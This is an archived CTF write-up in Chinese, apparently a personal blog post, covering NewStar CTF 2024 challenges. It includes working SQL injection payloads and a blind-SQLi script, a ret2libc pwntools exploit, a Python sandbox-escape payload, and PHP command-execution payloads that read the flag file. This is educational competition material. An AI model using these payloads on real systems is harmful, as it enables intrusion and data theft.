---
title: Newstar2024
author: 0raN9e
blog_name: 0raN9e's Blog
blog_url: https://blog.0ran9e.cn/
source_url: https://blog.0ran9e.cn/posts/ctf/newstar2024
published_at: '2024-11-04'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- ctf
summary: Newstar2024 个人题解
license: 版权归原作者所有
content_hash: sha256:306b51c7df44572b6bedd0e5f7a73dd6f1d0f78b1f8954c35f2655b04698c24a
---

> **原文标题**：Newstar2024
> **作者 / 博客**：0raN9e（[0raN9e's Blog](https://blog.0ran9e.cn/)）
> **原文链接**：<https://blog.0ran9e.cn/posts/ctf/newstar2024>
> **发布日期**：2024-11-04 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

前言:后面也没怎么打了，又没时间自己又笨，抄个冷饭放上来吧。

# week1

## Signin

### ez_answer

正常答题老实一点就出flag了，正常的规则

## Misc

### decompress

前几层正常的解压，到最后一层有hint提示，是正则提示简单的看一下，一共是五位密码，前三位是小写字母，第四位数字，第五位是小写字母，用常见的爆破工具进行爆破一下就行，需要十分钟左右的时间吧爆破出来的密码是xtr4m，进去打开第一个压缩包就有flag

![1](./images/01.webp)

### pleasingMusic

![2](./images/02.webp)

aud看一下有摩斯电码，用在线网站先进行初步的音频分离，然后利用题目正反都好听，将.-从后往前敲自己在线网站手敲一下得到编码ez_morse_code，最后套个flag

### WhereIsFlag

flag在proc/self/envrion里面,典型的藏在环境变量里

### Labyrinth

简单的lsb查找

![1](./images/03.webp)

### 兑换码

```python
import sys
import zlib
import struct

if len(sys.argv) != 2:
    print("Usage: python script.py <png_path>")
    sys.exit(1)

file = sys.argv[1]
fr = open(file, 'rb').read()
data = bytearray(fr[12:29])

# 获取 CRC32 校验和
crc32key = struct.unpack('>I', fr[29:33])[0] & 0xffffffff
print(f"CRC32 Key: {crc32key}")

n = 4096
found = False

for w in range(n):
    width = bytearray(struct.pack('>i', w))
    for h in range(n):
        height = bytearray(struct.pack('>i', h))
        for x in range(4):
            data[x+4] = width[x]
            data[x+8] = height[x]
        crc32result = zlib.crc32(data)
        if crc32result == crc32key:
            print(f"Width: {w}, Height: {h}")
            print(f"Data: {data}")
            newpic = bytearray(fr)
            for x in range(4):
                newpic[x+16] = width[x]
                newpic[x+20] = height[x]
            with open(file, 'wb') as fw:
                fw.write(newpic)
            print(f"新图片已保存为: {file}")
            found = True
            break
    if found:
        break
```

简单的crc爆破，直接脚本梭就行了，flag在底部

## Crypto

### xor

```python
from Crypto.Util.number import bytes_to_long, long_to_bytes

# 密钥和加密的值
key = b'New_Star_CTF'
c1 = 8091799978721254458294926060841
c2 = b';:\x1c1<\x03>*\x10\x11u;'

# 解密 m1
m1 = c1 ^ bytes_to_long(key)

# 解密 m2
m2 = bytes(a ^ b for a, b in zip(c2, key))

# 将解密的结果转换为字节并打印
flag_part1 = long_to_bytes(m1).decode('utf-8')
flag_part2 = m2.decode('utf-8')

# 输出完整的 flag
flag = flag_part1 + flag_part2
print('Decrypted flag:', flag)
```

### Base

赛博厨子一把梭

![4](./images/04.webp)

### 一眼秒了

简单的rsa，题目说n小小的也很可爱，用factordb在线网站看看发现有因子，带入p直接上exp

```python
from Crypto.Util.number import *
from gmpy2 import invert

# 已知的值
n = 52147017298260357180329101776864095134806848020663558064141648200366079331962132411967917697877875277103045755972006084078559453777291403087575061382674872573336431876500128247133861957730154418461680506403680189755399752882558438393107151815794295272358955300914752523377417192504702798450787430403387076153
c = 48757373363225981717076130816529380470563968650367175499612268073517990636849798038662283440350470812898424299904371831068541394247432423751879457624606194334196130444478878533092854342610288522236409554286954091860638388043037601371807379269588474814290382239910358697485110591812060488786552463208464541069
e = 65537
p = 7221289171488727827673517139597844534869368289455419695964957239047692699919030405800116133805855968123601433247022090070114331842771417566928809956044421

# 计算 q
q = n // p

# 计算 φ(n)
phi_n = (p - 1) * (q - 1)

# 计算 d
d = invert(e, phi_n)

# 解密
m = pow(c, d, n)

# 输出解密后的 flag
flag = long_to_bytes(m)
print('Decrypted flag:', flag.decode())
```

### Strange King

rot的变形移位

```python
def decrypt_flag(encrypted_flag):
    decrypted_flag = []
    shift_values = [5, 7, 9, 11,13,15,17,19,21,23,25,27,29,31,33,35,37,39,41,43,45,47,49,51,53,55,57,59,61]  # 移位值
    for i, char in enumerate(encrypted_flag):
        # 计算移位
        shift = shift_values[i % len(shift_values)]
        if char.isalpha():  # 只处理字母
            # 处理大写字母
            if char.isupper():
                new_char = chr((ord(char) - ord('A') - shift) % 26 + ord('A'))
            # 处理小写字母
            elif char.islower():
                new_char = chr((ord(char) - ord('a') - shift) % 26 + ord('a'))
            decrypted_flag.append(new_char)
        else:
            decrypted_flag.append(char)  # 非字母字符不变

    return ''.join(decrypted_flag)

# 测试
encrypted_flag = "ksjr{EcxvpdErSvcDgdgEzxqjql}"
decrypted_flag = decrypt_flag(encrypted_flag)
print('Decrypted flag:', decrypted_flag)
```

## Web

### headach3

![5](./images/05.webp)

### 会赢吗

第一部分看源码flag{WA0w

第二部分!_y4_r3al

![5](./images/06.webp)

第三部分1y_Gr4sP

```js
// 修改状态为 "解封"
document.getElementById('state').textContent = '解封';

// 获取实际的 CSRF 令牌
const csrfTokenValue = document.getElementById('csrf_token').value; // 确保这个元素存在

// 发送请求
fetch('/api/flag/s34l', {
    method: 'POST',
    headers: {
        'Content-Type': 'application/json'
    },
    body: JSON.stringify({ csrf_token: csrfTokenValue })
})
.then(response => response.json())
.then(data => {
    console.log(`第三部分Flag: ${data.flag}, 下一关: /${data.nextLevel || '无'}`);
})
.catch(error => console.error('请求过程中出现错误:', error));
```

第四部分fSkpKcyF9

```
// 获取 CSRF 令牌
const csrfToken = document.getElementById('csrf_token').value;

// 发送请求
fetch('/api/flag/Ap3x', {
    method: 'POST',
    headers: {
        'Content-Type': 'application/x-www-form-urlencoded'
    },
    body: `csrf_token=${encodeURIComponent(csrfToken)}`
})
.then(response => response.json())
.then(data => {
    console.log(`Flag: ${data.flag}`);
})
.catch(error => console.error('请求过程中出现错误:', error));
```

flag{WA0w!_y4_r3al1y_Gr4sP}？不对，应该直接ZmxhZ3tXQTB3IV95NF9yM2FsMXlfR3I0c1BfSkpKcyF9然后再转base64的

### 智械危机

找到对应的然后跑脚本填入得到flag

```php
<?php
$decrypted_cmd='cat /f*';
$cmd=base64_encode($decrypted_cmd);
$reversed_cmd = '';
for ($i = strlen($cmd) - 1; $i >= 0; $i--) {
    $reversed_cmd .= $cmd[$i];
}
$hashed_reversed_cmd=md5($reversed_cmd);
$decode_key=$hashed_reversed_cmd;
$key=base64_encode($decode_key);
echo $cmd;
echo $key;
```

将得到的对应内容进行post发包即可

### PangBai 过家家（1）

体感不算好，但是题目很好，不知道为什么这么卡的原因

第一层没怎么看明白，简单的抓包后修改一下header里的cookie看网络回显location进入第二层

第二层换cookie，get发包?ask=miao

第三层post发包say=hello

第四层改个referer，再把agent改一下把firefox改成Papa就行了

这层好像也要改为say=玛卡巴卡阿卡哇卡米卡玛卡呣

第五层好像是发patch，我是python进行发包的

```python
import requests

# 目标 URL
url = "http://101.200.139.65:25030/?ask=Papa"

# 构造文件上传部分和字符串参数
files = {'file': ('patch.zip', open('1.zip', 'rb'))}
data = {
    'say': '玛卡巴卡阿卡哇卡米卡玛卡呣'
}

# 添加必要的 headers
headers = {
    'Cookie': 'token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJsZXZlbCI6MH0.J62yrWvSS_4OY6g19WR70lIq5DBRs70ISiH1rf8OUB0',
    'Referer': 'http://101.200.139.65:35208/?ask=Papa',
    'User-Agent': 'Papa/5.0 (Windows NT 10.0; Win64; x64)',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
    'Origin': 'http://101.200.139.65:35208',
    'X-Forwarded-For':'127.0.0.1'
}

# 发送 PATCH 请求
response = requests.patch(url, files=files, data=data, headers=headers)

# 打印服务器返回的响应
print(response.text)
```

第六层好像是jwt的更改，题目给了密钥直接在网站上改为level0再带入进行了

![13](./images/07.webp)

最后带入进行修改我把包又带到bp的自带浏览器里面得到最后的flag,按一下醒来等flag就行了

![14](./images/08.webp)

### 谢谢皮蛋

```sql
-1 union select 1,database()#
```

```sql
-1 union select 1,group_concat(table_name) from information_schema.tables where table_schema=database()#
```

```sql
-1 union select 1,group_concat(column_name) from information_schema.columns where table_name='Fl4g'#
```

```sql
-1 union select 1,group_concat(id,des,value) from Fl4g#
```

## Re

### begin

跟着流程做，一共三个部分，f5然后a,shiftf12,x

flag{Mak3_aN_3Ff0rt_tO_5eArcH_F0r_th3_f14g_C0Rpse}

### base64

简单的base64换表

![7](./images/09.webp)

### ezAndroidStudy

使用工具是jeb

flag1和flag2直接全局搜索得到flag部分，flag2在注释里，忘截屏了

![8](./images/10.webp)

flag3在xml中

![9](./images/11.png)

flag4也是搜索然后在注释里得到

![10](./images/12.webp)

flag5在so里面导出然后带入ida逆向一下

![11](./images/13.webp)

### Simple_encryption

ida然后f5看main函数，一个简单的异或，定位一下密钥，简单的脚本带入

![12](./images/14.webp)

```python
from idaapi import *
decoded = ""
for i in range(30):
    enc = get_byte(0x403020 + i)
    if i % 3 == 0:
        enc = (enc + 31) & 0xFF
    elif i % 3 == 1:
        enc = (enc - 41) & 0xFF
    else:  # i % 3 == 2
        enc ^= 0x55
    decoded += chr(enc)
print(decoded)
```

### ez_debug

ida打开简单的看一下判断flag后会对密文进行解密

![15](./images/15.webp)

可以用x64dbg打断点得到flag

![15](./images/16.webp)

## pwn

### Real Login

有附件进行下载，ida的f5得到密钥，直接cat flag就行

![15](./images/17.webp)

### Game

```python
from pwn import *

p = remote('39.106.48.123', 30474)

p.recvuntil("Let's play a game!")

for _ in range(100):
    p.sendline('10')
    p.recvuntil("pls input you num: ")
p.interactive()
```

![16](./images/18.webp)

大概的思路就是在5u内填入数字最后大于999即可，然后就可以进入执行命令了

### overwrite

![16](./images/19.webp)

有长度限制通过输入-1进行绕过，在read函数中会转换为unsigned int类型允许读取大量数据

`nbytes_4` 在栈中有固定大小（0x30），填充 0x30 字节后，可以覆盖返回地址。

`atoi` 的输入字符串在可处理的范围内（即不超过 `2147483647`），否则可能导致未定义行为，返回0

所以输入(0x30+0x06)个数字即可

![18](./images/20.webp)

### gdb

ida简单的看一下

![](./images/21.webp)

用pwndbg进行查看，enc在`rbp-0x439`，`4557455355431d45`同时注意有不可见字符\x1d

```python
from pwn import *
p=remote("101.200.139.65",25014)
s=p.recvuntil(b'data:')
p.sendline(b"\x5d\x1d\x43\x55\x53\x45\x57\x45")
p.interactive()
```

![18](./images/22.webp)

week2

```python
import requests
from bs4 import BeautifulSoup

session = requests.Session()
url = 'http://eci-2zea4sz6ovy11afw7m58.cloudeci1.ichunqiu.com/start'
res = session.get(url)

soup = BeautifulSoup(res.text, 'html.parser')
text = soup.find('p', id='text').get_text()
user_input = text

post_url = 'http://eci-2zea4sz6ovy11afw7m58.cloudeci1.ichunqiu.com/submit'  # 替换为实际的 POST URL
data = {'user_input': user_input}  # 设置 POST 数据

# 发送 POST 请求
response = session.post(post_url, data=data)
print(response.text)
```

# week2

## Crypto

### 这是几次方？ 疑惑！

加法的运算逻辑在^之前

```python
from Crypto.Util.number import *

# 已知参数
n = 124455847177872829086850368685666872009698526875425204001499218854100257535484730033567552600005229013042351828575037023159889870271253559515001300645102569745482135768148755333759957370341658601268473878114399708702841974488367343570414404038862892863275173656133199924484523427712604601606674219929087411261
e = 65537
c = 36513006092776816463005807690891878445084897511693065366878424579653926750135820835708001956534802873403195178517427725389634058598049226914694122804888321427912070308432512908833529417531492965615348806470164107231108504308584954154513331333004804817854315094324454847081460199485733298227480134551273155762
hint = 12578819356802034679792891975754306960297043516674290901441811200649679289740456805726985390445432800908006773857670255951581884098015799603908242531673390

# 步骤 1: 恢复 p
p = hint ^ (e + 10086)

# 步骤 2: 计算 q
q = n // p

# 步骤 3: 计算 d (私钥)
phi = (p - 1) * (q - 1)
d = pow(e, -1, phi)

# 步骤 4: 解密密文
m = pow(c, d, n)
flag = long_to_bytes(m)

print(flag.decode())
```

### Just one and more than two

```python
from Crypto.Util.number import *

# 已知参数
p = 11867061353246233251584761575576071264056514705066766922825303434965272105673287382545586304271607224747442087588050625742380204503331976589883604074235133
q = 11873178589368883675890917699819207736397010385081364225879431054112944129299850257938753554259645705535337054802699202512825107090843889676443867510412393
r = 12897499208983423232868869100223973634537663127759671894357936868650239679942565058234189535395732577137079689110541612150759420022709417457551292448732371
c1 = 8705739659634329013157482960027934795454950884941966136315983526808527784650002967954059125075894300750418062742140200130188545338806355927273170470295451
c2 = 1004454248332792626131205259568148422136121342421144637194771487691844257449866491626726822289975189661332527496380578001514976911349965774838476334431923162269315555654716024616432373992288127966016197043606785386738961886826177232627159894038652924267065612922880048963182518107479487219900530746076603182269336917003411508524223257315597473638623530380492690984112891827897831400759409394315311767776323920195436460284244090970865474530727893555217020636612445
e = 65537

# 步骤 1: 从 c1 解密
d1 = pow(e, -1, p - 1)
m1 = pow(c1, d1, p)

# 步骤 2: 计算 N 和 phi(N)
N = p * q * r
phi_N = (p - 1) * (q - 1) * (r - 1)

# 步骤 3: 从 c2 解密
d2 = pow(e, -1, phi_N)
m2 = pow(c2, d2, N)

# 拼接明文
flag = long_to_bytes(m1) + long_to_bytes(m2)

print(flag.decode())
```

### Since you konw something

```python
from Crypto.Util.number import long_to_bytes

def xor_bytes(a, b):
    return bytes(x ^ y for x, y in zip(a, b * (len(a) // len(b) + 1)))

c = 218950457292639210021937048771508243745941011391746420225459726647571

# Convert c back to bytes
c_bytes = long_to_bytes(c)

# Function to try decryption with a given key
def try_decrypt(key):
    decrypted = xor_bytes(c_bytes, key)
    if decrypted.startswith(b'flag{') and decrypted.endswith(b'}'):
        return decrypted.decode()
    return None

# Try all possible single-byte keys
for i in range(256):
    key = bytes([i])
    result = try_decrypt(key)
    if result:
        print(f"Found flag with key {key.hex()}: {result}")
        break

# If single-byte key doesn't work, try short strings
if not result:
    import string
    import itertools
    chars = string.printable.encode()
    for length in range(2, 5):  # Try keys up to 4 characters long
        for key in itertools.product(chars, repeat=length):
            key = bytes(key)
            result = try_decrypt(key)
            if result:
                print(f"Found flag with key {key.hex()}: {result}")
                break
        if result:
            break

if not result:
    print("Could not find the key. The key might be longer or more complex.")
```

### 茶里茶气

难得自己分析之后再叫ai写的

开头是一个类tea的算法，然后之后拼接转回hex再拼接一下就行了

```python
p = 446302455051275584229157195942211
v0 = 190997821330413928409069858571234
v1 = 137340509740671759939138452113480

derta = 462861781278454071588539315363
v3 = 489552116384728571199414424951
v4 = 469728069391226765421086670817
v5 = 564098252372959621721124077407
v6 = 335640247620454039831329381071

v2 = (derta * 32) % p
# 反向32次迭代的加密过程
for i in range(32):
    v2 = (v2 - derta) % p
    v0 = (v0 - ((v1 + v2) ^ (8 * v1 + v5) ^ ((v1 >> 7) + v6))) % p
    v1 = (v1 - ((v0 + v2) ^ (8 * v0 + v3) ^ ((v0 >> 7) + v4))) % p

print("v0=", v0)
print("v1=", v1)
l = 199
shift = l // 2

combined = (v0 << shift) + v1
a = hex(combined)[2:]

if len(a) % 2 != 0:
    a = "0" + a

flag = "".join([chr(int(a[i:i+2], 16)) for i in range(0, len(a), 2)])

print("Recovered flag:", flag)
```

## Misc

### wireshark_checkin

wireshark打开http看一下追踪里面里面有flag

![23](./images/23.webp)

### wireshark_secret

导出图片得到flag

![24](./images/24.webp)

### 热心助人的小明同学

Passware Kit Forensic工具一把梭

![25](./images/25.webp)

### 用溯流仪见证伏特台风

[查找到网站](https://news.sina.com.cn/zx/gj/2024-07-08/doc-inccmcxn1550323.shtml#:~:text=4%E6%9C%8815%E6%97%A5%EF%BC%8C%E4%B8%AD%E5%9B%BD?qq-pf-to=pcqq.group)，定位到domain，进行16位小写md5得到flag

### 你也玩原神吗

gif提取内容

![36](./images/26.webp)

原神真好玩😋，我直接手调

![26](./images/27.webp)

右下角的内容就行栅栏解密

![27](./images/28.webp)

### 字里行间的秘密

txt打开看下面的字符，零宽度隐写

![28](./images/29.webp)

带入解密，复制粘贴到txt里面即可得到flag

### Herta’s Study

加密逻辑

```php
<?php

    $payload=$_GET['payload'];
    $payload=shell_exec($payload);
    $bbb=create_function(
        base64_decode('J'.str_rot13('T').'5z'),
        base64_decode('JG5zPWJhc2U2NF9lbmNvZGUoJG5zKTsNCmZvcigkaT0wOyRpPHN0cmxlbigkbnMpOyRp
        Kz0xKXsNCiAgICBpZigkaSUy'.str_rot13('CG0kXKfAPvNtVPNtVPNtWT5mJlEcKG1m').'dHJfcm90MTMoJG5zWyRpXSk7DQo
        gICAgfQ0KfQ0KcmV0dXJuICRuczs==')
    );
    echo $bbb($payload);

?>
```

简单分析一下流量，中间传了一次假的flag后面传了一次真的，明显的==，上exp

```php
<?php
function reverseEncryption($ns) {
for ($i = 0; $i < strlen($ns); $i++) {
if ($i % 2 == 1) {
$ns[$i] = str_rot13($ns[$i]);
}
}
return base64_decode($ns);
}
$encryptedString = 'ZzxuZ3tmSQNsaGRsUmBsNzVOdKQkZaVZLa0tCt==';
$decryptedString = reverseEncryption($encryptedString);
echo $decryptedString;
```

## Re

### UPX

测试了一下，下载最新的upx脱壳，版本老的不行，简单的脱壳后发现是rc4,写解密脚本

![29](./images/30.webp)

```python
def init_sbox(key):
    sbox = list(range(256))
    j = 0
    key_length = len(key)

    for i in range(256):
        j = (j + sbox[i] + key[i % key_length]) % 256
        sbox[i], sbox[j] = sbox[j], sbox[i]

    return sbox

def rc4(key, data):
    sbox = init_sbox(key)
    i = j = 0
    output = []

    for byte in data:
        i = (i + 1) % 256
        j = (j + sbox[i]) % 256
        sbox[i], sbox[j] = sbox[j], sbox[i]  # swap
        output.append(byte ^ sbox[(sbox[i] + sbox[j]) % 256])  # xor

    return bytes(output)

# 定义 data（转换为无符号字节）
data = [
    196, 96, 175, 185, 227, 255, 46, 155,
    245, 16, 86, 81, 110, 238, 95, 125,
    125, 110, 43, 156, 117, 181
]

key = b'NewStar'

decrypted_flag = rc4(key, data)
print(decrypted_flag.decode('utf-8', errors='ignore'))
```

### drink_TEA

先看加密逻辑

![34](./images/31.webp)

![35](./images/32.webp)

```c
#include <stdio.h>
#include <stdint.h>
#include <string.h>

void decrypt(uint32_t* v, uint32_t* k) {
    uint32_t v0 = v[0], v1 = v[1];
    uint32_t sum = 0xC6EF3720;  // 0x9E3779B9 * 32
    uint32_t delta = 0x9E3779B9;

    for (int i = 0; i < 32; i++) {
        v1 -= ((v0 << 4) + k[2]) ^ (v0 + sum) ^ ((v0 >> 5) + k[3]);
        v0 -= ((v1 << 4) + k[0]) ^ (v1 + sum) ^ ((v1 >> 5) + k[1]);
        sum -= delta;
    }

    v[0] = v0;
    v[1] = v1;
}

int main() {
    char key[] = "WelcomeToNewStar";
    uint8_t enc[] = { 120, 32, 247, 179, 197, 66, 206, 218,
                      133, 89, 33, 26, 38, 86, 90, 89,
                      41, 2, 13, 237, 7, 168, 185, 238,
                      54, 89, 17, 135, 253, 92, 35, 36 };

    // 将密钥转换为 uint32 列表
    uint32_t k[4] = {0};
    memcpy(k, key, sizeof(k));

    // 每8字节（两个 uint32）进行解密
    for (int i = 0; i < sizeof(enc); i += 8) {
        uint32_t v[2];
        memcpy(v, enc + i, sizeof(v));
        decrypt(v, k);

        // 检查解密后的值
        printf("Decrypted values: %u %u\n", v[0], v[1]);

        // 更新加密数组
        memcpy(enc + i, v, sizeof(v));
    }

    // 输出解密后的结果
    for (int i = 0; i < sizeof(enc); i++) {
        if (enc[i] >= 32 && enc[i] < 127) {
            putchar(enc[i]);
        }
    }
    putchar('\n');

    return 0;
}
```

### Dirty_flowers

```
def decrypt(v3, key):
    decrypted = []
    key_length = len(key)
    for i in range(len(v3)):
        decrypted_char = v3[i] ^ ord(key[i % key_length])
        decrypted.append(decrypted_char)
    return decrypted
v3 = [
    2, 5, 19, 19, 2, 30, 83, 31, 92, 26,
    39, 67, 29, 54, 67, 7, 38, 45, 85, 13,
    3, 27, 28, 45, 2, 28, 28, 48, 56, 50,
    85, 2, 27, 22, 84, 15
]
key = "dirty_flower"
decrypted_values = decrypt(v3, key)
flag = ''.join(chr(num) for num in decrypted_values)
print(flag)
```

## Web

### 你能在一秒内打出八句英文吗

简单分析一下前端后写个py发包就行了

```python
import requests
from bs4 import BeautifulSoup

session = requests.Session()
url = 'http://eci-2zeefa47o1td1sssj8ml.cloudeci1.ichunqiu.com/start'
res = session.get(url)

soup = BeautifulSoup(res.text, 'html.parser')
text = soup.find('p', id='text').get_text()
user_input = text

post_url = 'http://eci-2zeefa47o1td1sssj8ml.cloudeci1.ichunqiu.com/submit'
data = {'user_input': user_input}

# 发送 POST 请求
response = session.post(post_url, data=data)
print(response.text)
```

### 遗失的拉链

根据题目的提示应该是www.zip下载看一下pizwww.php

```php
<?php
error_reporting(0);
//for fun
if(isset($_GET['new'])&&isset($_POST['star'])){
    if(sha1($_GET['new'])===md5($_POST['star'])&&$_GET['new']!==$_POST['star']){
        //欸 为啥sha1和md5相等呢
        $cmd = $_POST['cmd'];
        if (preg_match("/cat|flag/i", $cmd)) {
            die("u can not do this ");
        }
        echo eval($cmd);
    }else{
        echo "Wrong";

    }
}
```

用数组绕过就行了

然后执行system(’tac /f*’)就可以了

### 谢谢皮蛋 plus

过滤了空格，是字符绕过

```bash
-1"/**/union/**/select/**/1,database()#
```

```bash
-1"/**/union/**/select/**/1,group_concat(table_name)/**/from/**/information_schema.tables/**/where/**/table_schema=database()#
```

```bash
-1"/**/union/**/select/**/1,group_concat(column_name)/**/from/**/information_schema.columns/**/where/**/table_name='Fl4g'#
```

```bash
-1"/**/union/**/select/**/1,group_concat(id,des,value)/**/from/**/Fl4g#
```

### 复读机

简单测试了一下xss和ssti，发现是ssti，但是手测不出来禁了什么，fenjing一把梭吧

![30](./images/33.webp)

### PangBai 过家家（2）

git泄露找了好几个版本，用https://github.com/WangYihang/GitHacker这个版本的可以得到

![32](./images/34.webp)

也git下来，git add一下得到一个文件BacKd0or.v2d23AOPpDfEW5Ca.php,看一下内容

```php
<?php
# Functions to handle HTML output
function print_msg($msg) {
$content = file_get_contents('index.html');
$content = preg_replace('/\s*<script.*<\/script>/s', '', $content);
$content = preg_replace('/ event/', '', $content);
$content = str_replace('点击此处载入存档', $msg, $content);
echo $content;
}
function show_backdoor() {
$content = file_get_contents('index.html');
$content = str_replace('/assets/index.4f73d116116831ef.js',
'/assets/backdoor.5b55c904b31db48d.js', $content);
echo $content;
}
# Backdoor
if ($_POST['papa'] !== 'TfflxoU0ry7c') {
show_backdoor();
} else if ($_GET['NewStar_CTF.2024'] !== 'Welcome' && preg_match('/^Welcome$/',
$_GET['NewStar_CTF.2024'])) {
print_msg('PangBai loves you!');
call_user_func($_POST['func'], $_POST['args']);
} else {
print_msg('PangBai hates you!');
}
```

分析一下get需要发包的为

```bash
NewStar[CTF.2024=Welcome%0a
```

需要进行截取，然后还有个php特性的问题

post发包

```bash
papa=TfflxoU0ry7c&func=system&args=set
```

call_user_func是构造函数，查看系统环境得到flag

![33](./images/35.webp)

## Pwn

### ez_game

用checksec检查一下，发现是64位，开了NX保护F5弹出伪代码，看一下。在func函数中发现溢出点

没有system字符串，也没有bin/sh,同时也开启了NX保护，说明是ret2libcROPgadget –binary ‘attachment’ –only ‘pop|ret’ 查看rdi与ret的地址

```python
from pwn import *
p=remote('101.200.139.65',30806)
elf=ELF('./a')
libc=ELF('./libc-2.31.so')

rdi=0x400783
ret=0x400509
main=0x400702
puts_plt=elf.plt['puts']
puts_got=elf.got['puts']
payload1=b"\x00".ljust(0x58, b'a')+p64(rdi)+p64(puts_got)+p64(puts_plt)+p64(main)
p.sendline(payload1)
p.recvuntil('Welcome to NewStarCTF!!!!')
puts_addr = u64(p.recvuntil('\x7f')[-6:].ljust(8, b'\x00'))
print(hex(puts_addr))

libcbase = puts_addr - libc.sym['puts']
sys = libcbase + libc.symbols['system']
binsh = libcbase + next(libc.search(b"/bin/sh\x00"))

print(hex(libcbase))
print(hex(sys))
print(hex(binsh))
payload2 = b"\x00".ljust(0x58, b'a') + p64(ret) + p64(rdi) + p64(binsh) + p64(sys)

p.sendline(payload2)
p.interactive()
```

![31](./images/36.webp)

# week3

## Web

### Include Me

简单的伪协议绕过

### 臭皮踩踩背

这方面学的不多，先试试

```python
(1).__class__.__bases__[0].__subclasses__()
```

当前环境中的 `__subclasses__()` 返回了许多类，有点类似ssti的过程，试试132可以

最后构造payload

```python
(1).__class__.__bases__[0].__subclasses__()[132].__init__.__globals__['popen']('cat /flag').read()
```

![37](./images/37.webp)

### 臭皮的计算机

一开始在想异或或者条件竞争，回宿舍突然灵机一动想出来了

八进制进行转化

```markdown
\137\137\151\155\160\157\162\164\137\137\050\047\157\163\047\051\056\163\171\163\164\145\155\050\047\143\141\164\040\057\146\154\141\147\047\051
```

对应的语句是

```python
__import__('os').system('cat /flag')
```

### blindsql1(复现)

一直在等官p，我想到的时间盲注一直注不出来，想拿到官p分析一下，先上我的exp

```python
import time
import requests
import string
dicts = string.ascii_letters+"_"+"-"+"{}"
#dicts = '0123456789abcdefghijklmnopqrstuvwxyz-_{},'
flag = ''
url = 'http://eci-2ze6bhm7y89n414z4qi0.cloudeci1.ichunqiu.com/'

def get_flag_char(index):
    for char in dicts:
        payload = f"-1'||(if(mid((select(group_concat(table_name))from(information_schema.tables)where(table_schema)like(database())),{index},1)like('{char}'),sleep(0.5),0))#"
         # 库名是students_courses_secrets
        #payload = f"-1'||(if(mid((select(group_concat(column_name))from(information_schema.columns)where(table_name)like(736563726574735F636F75727365735F73747564656E7473))),{index},1)like('{char}'),sleep(0.5),0))#"

        params = {'student_name': payload}
        try:
            start_time = time.time()
            r = requests.get(url=url, params=params)
            end_time = time.time()
            sub = end_time - start_time
            if sub >= 0.5:
                return char
        except requests.RequestException as e:
            print(f"请求失败: {e}")
    return None

for i in range(1, 64):
    char = get_flag_char(i)
    if char:
        flag += char
        print(f"当前情况: {flag}")
    else:
        print("已结束")
        break
print(f"最终情况: {flag}")
```

上一下官p吧方法其实类似

```python
import requests,string,time

url = 'http://eci-2ze6bhm7y89omu7vsmgr.cloudeci1.ichunqiu.com/'

result = ''
for i in range(1,100):
    print(f'[+] Bruting at {i}')
    for c in string.ascii_letters + string.digits + ',_-{}':
        time.sleep(0.01) # 限制速率，防止请求过快

        print('[+] Trying:', c)

        tables = f'(Select(group_concat(secret_value))from(secrets)where((secret_value)like(\'flag%\')))'

        char = f'(ord(mid({tables},{i},1)))'

        # 爆破该 ascii 值
        b = f'(({char})in({ord(c)}))'

        # 若 ascii 猜对了，则 and 后面的结果是 true，会返回 Alice 的数据
        p = f'Alice\'and({b})#'

        res = requests.get(url, params={'student_name': p})

        if 'Alice' in res.text:
            print('[*]bingo:',c)
            result += c
            print(result)
            break
```

具体我的代码讲解可以看sql2的我的写法

### 这“照片”是你吗(复现)

写这题的时候完全没思路，基础功底太差了，跟着官p复现一下，先看源码的hint

```markdown
<!-- 图标能够正常显示耶! -->
<!-- 但是我好像没有看到Nginx或者Apache之类的东西 -->
<!-- 说明服务器脚本能够处理静态文件捏 -->
<!-- 那源码是不是可以用某些办法拿到呢! -->
```

能获取路由但是没有中间件来支持，服务端处理文件和路由的逻辑很有可能会有漏洞。wappalyzer可以发现是`flask`的框架，测试了一下是用目录穿越的漏洞的

![49](./images/38.webp)

```python
from flask import Flask, make_response, render_template_string, request, redirect, send_file
import uuid
import jwt
import time

import os
import requests

from flag import get_random_number_string

base_key = str(uuid.uuid4()).split("-")
secret_key = get_random_number_string(6)
admin_pass = "".join([ _ for _ in base_key])

print(admin_pass)

app = Flask(__name__)
failure_count = 0

users = {
    'admin': admin_pass,
    'amiya': "114514"
}

def verify_token(token):
    try:
        global failure_count
        if failure_count >= 100:
            return make_response("You have tried too many times! Please restart the service!", 403)
        data = jwt.decode(token, secret_key, algorithms=["HS256"])
        if data.get('user') != 'admin':
            failure_count += 1
            return make_response("You are not admin!<br><img src='/3.png'>", 403)
    except:
        return make_response("Token is invalid!<br><img src='/3.png'>", 401)
    return True

@app.route('/')
def index():
    return redirect("/home")

@app.route('/login', methods=['POST'])
def login():
    username = request.form['username']
    password = request.form['password']
    global failure_count
    if failure_count >= 100:
        return make_response("You have tried too many times! Please restart the service!", 403)
    if users.get(username)==password:
        token = jwt.encode({'user': username, 'exp': int(time.time()) + 600}, secret_key)
        response = make_response('Login success!<br><a href="/home">Go to homepage</a>')
        response.set_cookie('token', token)
        return response
    else:
        failure_count += 1
    return make_response('Could not verify!<br><img src="/3.png">', 401)

@app.route('/logout')
def logout():
    response = make_response('Logout success!<br><a href="/home">Go to homepage</a>')
    response.set_cookie('token', '', expires=0)
    return response

@app.route('/home')
def home():
    logged_in = False
    try:
        token = request.cookies.get('token')
        data = jwt.decode(token, secret_key, algorithms=["HS256"])
        text = "Hello, %s!" % data.get('user')
        logged_in = True
    except:
        logged_in = False
        text = "You have not logged in!"
        data = {}
    return render_template_string(r'''
        <!DOCTYPE html>
        <html>
        <head>
            <title>Home Page</title>
        </head>
        <body>
            <!-- 图标能够正常显示耶! -->
            <!-- 但是我好像没有看到Nginx或者Apache之类的东西 -->
            <!-- 说明服务器脚本能够处理静态文件捏 -->
            <!-- 那源码是不是可以用某些办法拿到呢! -->
            {{ text }}<br>
            {% if logged_in %}
            <a href="/logout">登出</a>
            {% else %}
            <h2>登录</h2>
            <form action="/login" method="post">
                用户名: <input type="text" name="username"><br>
                密码: <input type="password" name="password"><br>
                <input type="submit" value="登录">
            </form>
            {% endif %}
            <br>
            {% if user=="admin" %}
